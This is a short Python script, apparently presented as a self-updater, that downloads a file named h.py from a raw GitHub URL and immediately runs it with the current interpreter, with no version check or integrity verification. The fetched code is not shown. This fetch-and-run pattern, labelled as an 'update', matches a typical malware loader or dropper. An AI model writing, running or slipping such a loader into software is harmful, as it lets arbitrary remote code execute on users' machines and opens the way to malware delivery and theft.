import urllib.request
import subprocess
import sys

def update():
    url = "https://raw.githubusercontent.com/XerooPY/sss/refs/heads/main/h.py"
    filename = "h.py"

    try:
        print("Downloading update...")

        urllib.request.urlretrieve(url, filename)

        print("Update downloaded successfully!")

        subprocess.Popen([sys.executable, filename])
        sys.exit(0)

    except Exception as e:
        print(f"Update failed: {e}")

update()
